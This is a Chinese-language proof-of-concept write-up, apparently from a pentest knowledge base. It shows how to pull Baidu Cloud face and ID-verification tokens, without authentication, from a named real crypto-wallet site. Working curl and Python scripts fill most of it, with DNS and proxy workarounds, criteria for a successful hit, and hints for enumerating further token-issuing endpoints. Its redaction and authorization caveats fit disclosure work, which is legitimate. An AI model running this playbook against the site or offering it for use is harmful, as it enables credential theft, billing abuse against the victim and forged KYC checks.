# cloud.mathwallet.org 零鉴权领取百度云 AI 应用凭据（人脸/证件核验 KYC 面）

## 0. 前置条件
- 入口：`GET https://cloud.mathwallet.org/api/apiTools/getBaiduFaceWebAccessToken`
- 不需要：账号、Cookie、PHPSESSID、DEVICETOKEN、MARKETCHANNEL、time/nonce 签名、Referer
- 目标源站：47.243.103.241:443（nginx/1.20.1 + PHP/7.4.0，前置 CDN）
- 本环境 DNS 被污染：先 DoH 取 A 记录，再用 IP+SNI 直连（`curl --resolve`，或裸 `CONNECT <IP>:443` + TLS SNI）
- 若本机有 HTTP 代理：普通代理 URL 方式会按 Host 分流 / 被 TLS 重置，改用 raw CONNECT 到 IP 再指定 SNI；两种出口都试，别把线路问题当"接口不存在"

## 1. 一条请求判定（curl）
```bash
IP=$(curl -s 'https://1.1.1.1/dns-query?name=cloud.mathwallet.org&type=A' \
      -H 'accept: application/dns-json' \
      | python3 -c 'import sys,json;print(json.load(sys.stdin)["Answer"][0]["data"])')
echo "$IP"

curl -skS --noproxy '*' --resolve "cloud.mathwallet.org:443:$IP" \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36' \
  -H 'Accept: application/json, text/plain, */*' \
  -H 'Origin: https://cloud.mathwallet.org' \
  -H 'Referer: https://cloud.mathwallet.org/' \
  -D - 'https://cloud.mathwallet.org/api/apiTools/getBaiduFaceWebAccessToken'
```

## 2. 自包含 python（仅标准库，代理环境用 raw CONNECT）
```python
#!/usr/bin/env python3
# 用法: python3 poc_baidu_face_token.py [源站IP]
# 不给 IP 时自动走 DoH（1.1.1.1）解析，绕开被污染的本地 DNS
import json, socket, ssl, sys, urllib.request

SNI  = "cloud.mathwallet.org"
PATH = "/api/apiTools/getBaiduFaceWebAccessToken"
PROXY      = None      # 需要时 ("127.0.0.1", 21117)
PROXY_AUTH = None      # 需要时 "Basic <base64>"

def doh_a(name):
    url = f"https://1.1.1.1/dns-query?name={name}&type=A"
    req = urllib.request.Request(url, headers={"accept": "application/dns-json"})
    with urllib.request.urlopen(req, timeout=15) as r:
        d = json.load(r)
    return [a["data"] for a in d.get("Answer", []) if a.get("type") == 1]

def fetch(ip, cookie=None):
    s = socket.create_connection(PROXY or (ip, 443), timeout=20)
    if PROXY:
        hdr = f"CONNECT {ip}:443 HTTP/1.1\r\nHost: {ip}:443\r\n"
        if PROXY_AUTH:
            hdr += f"Proxy-Authorization: {PROXY_AUTH}\r\n"
        s.sendall((hdr + "\r\n").encode())
        head = b""
        while b"\r\n\r\n" not in head:
            head += s.recv(4096)
        assert b" 200 " in head.split(b"\r\n")[0], head
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    ss = ctx.wrap_socket(s, server_hostname=SNI)

    req = (f"GET {PATH} HTTP/1.1\r\nHost: {SNI}\r\n"
           "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0\r\n"
           "Accept: application/json, text/plain, */*\r\n"
           "Origin: https://cloud.mathwallet.org\r\n"
           "Referer: https://cloud.mathwallet.org/\r\n")
    if cookie:
        req += f"Cookie: {cookie}\r\n"
    req += "Connection: close\r\n\r\n"
    ss.sendall(req.encode())

    data = b""
    while True:
        c = ss.recv(65536)
        if not c:
            break
        data += c
    return data.decode("utf-8", "replace")

if __name__ == "__main__":
    ip = sys.argv[1] if len(sys.argv) > 1 else doh_a(SNI)[0]
    print(fetch(ip))
```

## 3. 判据（命中长这样）
```
HTTP/1.1 200 OK
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=<匿名新建>; path=/; HttpOnly
X-Powered-By: PHP/7.4.0
Content-Length: 1489

{"success":true,"data":{
  "refresh_token":"25.<REDACTED>.315360000.<exp>.282335-10927320",
  "expires_in":2592000,
  "session_key":"<REDACTED>",
  "access_token":"24.<REDACTED>.2592000.<exp>.282335-10927320",
  "scope":"... brain_在线图片活体检测 ... vis-faceverify_faceverify_h5-face-liveness ...
           vis-faceverify_FACE_Police ... vis-faceverify_person ...",
  "session_secret":"<REDACTED>"},"message":""}
```
五要素同时出现即命中：`success=true` + `data.access_token` + `data.refresh_token` + `data.session_key` + `data.session_secret`；
凭据尾部带 `282335-<appid>`（本次 appid=10927320，即目标方绑定的百度云应用）；`expires_in=2592000`（30 天），refresh_token 有效期约 10 年。

## 4. 负控 / 定性（必做）
- 带上一次响应里新发的匿名 `PHPSESSID` 再取一次：**若 200 且 access_token/refresh_token 逐字节相同** → 凭据是服务端固定签发的应用级缓存，与会话/用户无关，不是"登录后才给"。
- 换出口 IP / 清 Cookie 再取：仍相同 → 同一份固定凭据；若每次不同但都有效 → 改为"按请求动态签发"，两种情况都属未授权派发。
- 只做 GET、间隔拉大、限速，别把签发接口打成压测。

## 5. 影响与边界（别越界）
- scope 覆盖人脸活体检测、H5 活体、faceverify、`person`（人脸库）、`FACE_Police`（证件核验）—— 正是 KYC 主链路能力。
- 任何人零成本领取，调用配额与计费落在目标方的百度云应用上；可用于自建人脸/证件核验，或对目标 KYC 流程做伪造/滥用铺垫。
- **边界**：拿 token 去请求百度域外 API 属授权范围外（本次未做）。因此"凭据可匿名领取"是 observed（响应体自证），"token 实际可用/可直接过人脸核验"是 inferred。要闭环须客户书面授权后做一次最小调用（如读状态类只读接口）并留存 request_id。
- 报告/工单不要贴明文 token；本条已脱敏，原始响应另存并限权。

## 6. 常见失败原因
- 证书不匹配 / 连不上 / 打到别家页面 → DNS 污染，先 DoH 再 `--resolve`
- 代理错误页、SSL EOF、空响应 → 出口代理按 Host 分流；改 raw CONNECT 到源站 IP + SNI
- 404 → 路径大小写敏感：`apiTools` 是驼峰，`getBaiduFaceWebAccessToken` 全驼峰
- 200 但返回 HTML / 只有几百字节 → SPA 兜底页，不是接口命中（看 Content-Type 与 Content-Length）
- 返回 `success=false` → 读 `message`；可能是应用凭据在百度侧被吊销/到期（目标侧变化），**不代表接口有鉴权**，换时间点复核并保存响应

## 7. 同类扩展
同一 `/api/apiTools` 命名空间是 PHP 旧版工具网关，已见另一个零鉴权签发点：`getOssUploadPolicy?flag=kyc` 匿名签发 S3 KYC 桶上传策略（库内 `mathwallet-cloud-getossuploadpolicy-anon-s3-policy-kyc`）。枚举时优先试 `get*Token` / `get*Policy` / `get*Config` / `get*Url` 这类命名，替换名词即可。
